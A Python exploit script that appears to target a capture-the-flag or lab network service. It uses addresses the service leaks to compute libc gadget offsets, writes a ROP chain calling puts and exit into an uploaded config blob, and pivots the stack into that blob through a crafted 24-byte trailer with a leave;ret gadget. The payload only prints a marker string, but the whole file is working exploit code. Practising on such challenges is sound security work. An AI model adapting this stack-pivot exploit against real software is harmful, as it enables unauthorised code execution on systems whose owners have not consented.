import socket
import struct
import re
import json
import time

def get_target():
    with open('metadata.json') as f:
        d = json.load(f)
    entry = d.get('instance_info', {}).get('active_instance')
    parts = entry.split()
    return parts[1], int(parts[2])

def recv_until(s, delim):
    buf = b""
    while delim not in buf:
        chunk = s.recv(1)
        if not chunk:
            break
        buf += chunk
    return buf

def p64(val):
    return struct.pack('<Q', val)

def test_puts_pivot():
    host, port = get_target()
    print(f"[*] Connecting to {host}:{port}...")
    s = socket.socket()
    s.settimeout(5.0)
    s.connect((host, port))

    banner = recv_until(s, b'gateway> ').decode('latin1')
    m_sys = re.search(r'libc\.system @ (0x[0-9a-fA-F]+)', banner)
    m_blob = re.search(r'operator_blob @ (0x[0-9a-fA-F]+)', banner)

    system_addr = int(m_sys.group(1), 16)
    blob_addr = int(m_blob.group(1), 16)
    libc_base = system_addr - 0x50d70

    pop_rdi = libc_base + 0x2a3e5
    ret = libc_base + 0x29139
    puts_addr = libc_base + 0x80e50
    exit_addr = libc_base + 0x455f0
    leave_ret = libc_base + 0x4da83

    # String to print
    msg = b"HELLO_FROM_ROP_PIVOT\x00"
    msg_addr = blob_addr + 0x10

    blob_data = bytearray(512)
    blob_data[0x10:0x10+len(msg)] = msg

    # Fake stack at offset 0x100
    fake_rbp = blob_addr + 0x100
    rop = [
        blob_addr + 0x180,  # dummy RBP
        ret,                # alignment
        pop_rdi,            # pop rdi ; ret
        msg_addr,           # arg1: msg_addr
        puts_addr,          # puts(msg_addr)
        exit_addr,          # exit(0)
    ]
    rop_bytes = b"".join(p64(x) for x in rop)
    blob_data[0x100:0x100+len(rop_bytes)] = rop_bytes

    print("[*] Uploading Palace into operator_blob...")
    s.sendall(b'config\n')
    recv_until(s, b'config> length (1..512): ')
    s.sendall(b'512\n')
    recv_until(s, b'raw bytes:\n')
    s.sendall(bytes(blob_data))
    recv_until(s, b'gateway> ')

    print("[*] Triggering ping with trailer pivot...")
    s.sendall(b'ping\n')
    recv_until(s, b'diagnostic message (line): ')
    s.sendall(b'probe\n')
    recv_until(s, b'send 24-byte diagnostic trailer:\n')

    trailer = p64(fake_rbp) + p64(leave_ret) + p64(0)
    assert len(trailer) == 24
    s.sendall(trailer)

    flushed = recv_until(s, b'pipeline flushed.\n')
    print(f"[+] Flushed: {flushed}")

    time.sleep(0.3)
    try:
        res = s.recv(4096)
        print(f"[!] RECEIVED:\n{repr(res)}")
    except Exception as e:
        print(f"[-] Recv exc: {e}")
    s.close()

if __name__ == '__main__':
    test_puts_pivot()
